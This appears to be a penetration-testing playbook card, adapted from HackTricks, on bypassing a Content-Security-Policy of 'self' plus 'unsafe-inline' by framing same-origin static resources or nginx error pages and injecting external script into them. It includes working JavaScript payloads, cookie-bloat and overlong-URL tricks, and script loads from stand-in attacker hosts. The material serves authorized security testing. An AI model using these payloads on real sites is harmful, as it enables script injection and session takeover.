# CSP Bypass via 'self' + 'unsafe-inline' with Iframes

`pentesting-web/content-security-policy-csp-bypass/csp-bypass-self-+-unsafe-inline-with-iframes.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/content-security-policy-csp-bypass/csp-bypass-self-+-unsafe-inline-with-iframes.md)

> When CSP allows 'self' and 'unsafe-inline' but no 'unsafe-eval', an attacker with inline-code execution loads a same-origin non-HTML/error response in an iframe to get a less-restricted child document and inject an external script.

## Fire when you see (fingerprints)
- Response header Content-Security-Policy: default-src 'self' 'unsafe-inline'
- script-src absent (so default-src is the fallback)
- 'unsafe-eval' absent (eval/setTimeout-string blocked)
- Attacker already has inline JS execution in the protected parent but needs to load an external script
- Same-origin static resources (robots.txt, favicon.ico, CSS) served without their own CSP
- nginx or reverse proxy returning same-origin error pages without CSP


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* read the `Content-Security-Policy` response header on the protected pages · *expect:* `default-src 'self' 'unsafe-inline'` with NO `script-src` and NO `'unsafe-eval'` · *→* pass: P1 · fail: `script-src` present with nonce/hash, or `'unsafe-eval'` present (a different bypass), or no `'unsafe-inline'` → this class not present, stop.
- [P0.2] *trigger:* this is an escalation of an EXISTING inline-JS foothold — confirm you already have inline execution in the protected parent (your controlled HTML/JS injection landing in `'unsafe-inline'` scope). proxy on; baseline the CSP header + the inline sink · floor: no inline foothold ⇒ card dormant (the iframe trick is not a standalone bug).

**P1 · Surface mapping**
- [P1.1] enumerate same-origin resources that render as a framable document with no CSP of their own — `robots.txt`, `favicon.ico`, `*.css`, static text/JSON.
- [P1.2] enumerate same-origin error-page generators lacking CSP — nginx 400/414 (`/%2e%2e%2f`, overlong URL), request-too-large (oversized cookie), reverse-proxy 404/50x.

**P2 · Detection probes**
- [P2.1] *do:* frame a same-origin static resource (`/css/bootstrap.min.css`) and test `frame.contentDocument` access from the parent (Payloads) · *expect:* `contentDocument` readable (same-origin, no XFO/`frame-ancestors` block) AND no CSP on the child · *→* pass: P3 · fail: error-page variant.
- [P2.2] *do:* frame `/%2e%2e%2f` and the overlong-URL variant · *expect:* an nginx error document, same-origin, no CSP header · *→* pass: P3.
- [P2.3] *do:* cookie-bloat variant — 5×4000-byte cookies then frame `/` (Payloads) · *expect:* a request-too-large error page without CSP · floor: clear the test cookies (`Max-Age=0`) immediately after — do not wedge the browser/session.

**P3 · Confirmation**
- [P3.1] *do:* set `frame.onload` BEFORE `frame.src` (error-based variants), then append `<script src=//attacker.tld/csp.js>` to the child `contentDocument.head` · *expect:* the external script executes (a benign beacon hits attacker) — baseline: the same append in the parent is CSP-blocked (console violation) · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* load a benign external marker/beacon script into the child · *expect:* arbitrary external JS runs in a same-origin context, defeating `script-src 'self'` · floor: benign payload only.
- [P4.2] *do:* from the child script, read one same-origin authed response (e.g. `/account` JSON) or perform one same-origin state action · *expect:* capability demonstrated · floor: your own account, one-record proof, then stop.

**P5 · Escalation & chaining**
- [P5.1] same-origin external script = full DOM/session reach → chain to ATO (read authed data / forge a state-changing request); the ceiling is bounded by the pre-existing inline-execution bug, so honest severity names the chain, not the iframe trick alone (Related: content-security-policy-csp-bypass index, iframe sandbox / same-origin DOM access).

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: the CSP header + baseline (external script blocked in parent, console CSP violation) + modified (the same script executing via the framed child) + the changed variable (child doc vs parent) + a beacon/exec screenshot + HAR. Run the 8-gate. Severity = the external script's demonstrated capability given the underlying injection; the bypass with no inline foothold is not a finding.

**P7 · Write-back**
- record confirmed / refuted (all static + error responses inherit the parent CSP) / blocked-by-control (`frame-ancestors`/XFO blocks same-origin framing, or children carry their own CSP) + evidence ref to this card's `## Live results` and engagement memory; refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator (headless browser) replays the chain and observes a benign EXTERNAL script actually EXECUTE inside the same-origin framed child (a sentinel `window.__x` set / `console.log` marker / beacon to the operator collector) while the IDENTICAL `appendChild` in the protected PARENT is CSP-blocked (console violation) — the parent-blocked vs child-executes diff is the signal, not that the `<script>` tag is present in markup. The framed child must be confirmed same-origin and carrying NO CSP of its own.
- **Success shapes:** static-resource child rendered as a document (`/css/bootstrap.min.css`, `robots.txt`, `favicon.ico`) with readable `contentDocument`; nginx/proxy error-page child (`/%2e%2e%2f`, overlong `/`+`A`×20000, oversized-cookie request-too-large) — for error variants `frame.onload` is set BEFORE `frame.src`. Behaviour is content-type-/header-/browser-dependent; a child that inherits the parent CSP or is blocked by `frame-ancestors`/XFO is a true negative, not a missing shape.
- **Benign proof (floor):** load one benign marker/beacon script into the child and STOP; any same-origin read/action is own-account, one record; clear cookie-bloat test cookies (`Max-Age=0`) immediately. The bypass with NO pre-existing inline-exec foothold is `unreached`, not a finding.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: the demonstrated capability of the external script given the underlying injection — the inline-exec foothold is the precondition, the chained reach (session/action as the authed principal → ATO) is the impact; the iframe trick alone is Low/hardening.
- **Fallback:** clean deterministic oracle (child-executes vs parent-blocked, same-origin + no-child-CSP confirmed).

**Dedup:** collapse-by-root-cause · key = the origin's CSP posture (`default-src 'self' 'unsafe-inline'`, no `script-src`, framable same-origin resources/error pages carrying no child CSP) — one configuration fix — with the set of framable child resources counted (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Frame a same-origin text/image/static resource and test whether frame.contentDocument is accessible from the parent
- Frame a same-origin error document and test DOM access
- Confirm the framed child response carries no CSP of its own and stays same-origin


## Exploitation
- Create an iframe pointing at a same-origin resource rendered as a document (robots.txt, favicon.ico, bootstrap.min.css), onload append a <script src=//attacker/csp.js> to frame.contentDocument.head
- Via errors: frame /%2e%2e%2f or a 20000-char URL to induce an nginx error page with no CSP
- Via cookie bloat: set several 4000-byte cookies then frame / to trigger a request-too-large error page, then inject script into it


## Escalation
- Loaded external script runs in a same-origin context, defeating the script-src restriction
- Attach frame.onload handler BEFORE setting frame.src on error-based variants so the child is loaded before modification


## Bypasses
- Static resource framed as document → child inherits no CSP → inject external script
- nginx error page (path traversal %2e%2e%2f) as unprotected child document
- Overlong-URL error page
- Oversized-cookie error page


## Payloads
```
frame=document.createElement('iframe'); frame.onload=()=>{s=document.createElement('script');s.src='//example.com/csp.js';frame.contentDocument.head.appendChild(s)}; frame.src='/css/bootstrap.min.css'; document.body.appendChild(frame)
frame.src='/%2e%2e%2f'
frame.src='/'+'A'.repeat(20000)
for(i=0;i<5;i++)document.cookie=i+'='+'a'.repeat(4000)
```


## Notes
- Behavior is content-type-, header-, and browser-dependent — verify on the exact target, not universal
- Remember to clear test cookies (Max-Age=0) after the cookie-bloat variant


## Related
- pentesting-web/content-security-policy-csp-bypass
- iframe sandbox / same-origin DOM access
